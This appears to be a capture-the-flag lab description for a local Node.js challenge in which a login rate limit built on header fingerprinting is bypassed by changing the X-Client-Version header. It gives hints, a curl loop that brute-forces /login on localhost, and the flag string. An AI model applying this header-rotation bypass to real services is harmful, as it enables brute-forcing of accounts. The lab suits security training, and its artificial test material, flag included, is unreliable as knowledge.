# Distributed Bypass — Hard (Multi-Header Device Fingerprint)
**Port:** 10603 | **Stack:** Node.js

## Objective
Rate limit is a SHA-256 fingerprint of 5 headers: real IP (immutable) + UA + Accept-Language + Accept-Encoding + `X-Client-Version`. Identify which headers contribute via `/api/fingerprint`, then rotate any one.
Flag: `FLAG{distributed_bypass_hard_ok}`

## Hints
1. Hit `GET /api/fingerprint` — it echoes the hash and all five component values.
2. Change one header (e.g. `X-Client-Version: v2.0`) and check the fingerprint again — it changes.
3. Now you know what to rotate. Change `X-Client-Version` on every request.

## Curl Hints
```bash
curl http://localhost:10603/api/fingerprint
for i in $(seq 1 10); do
  curl -s -X POST http://localhost:10603/login -d "username=admin&password=S3cret!" \
    -H "X-Client-Version: v$i.0" | grep -q FLAG && echo "HIT" && break
done
```
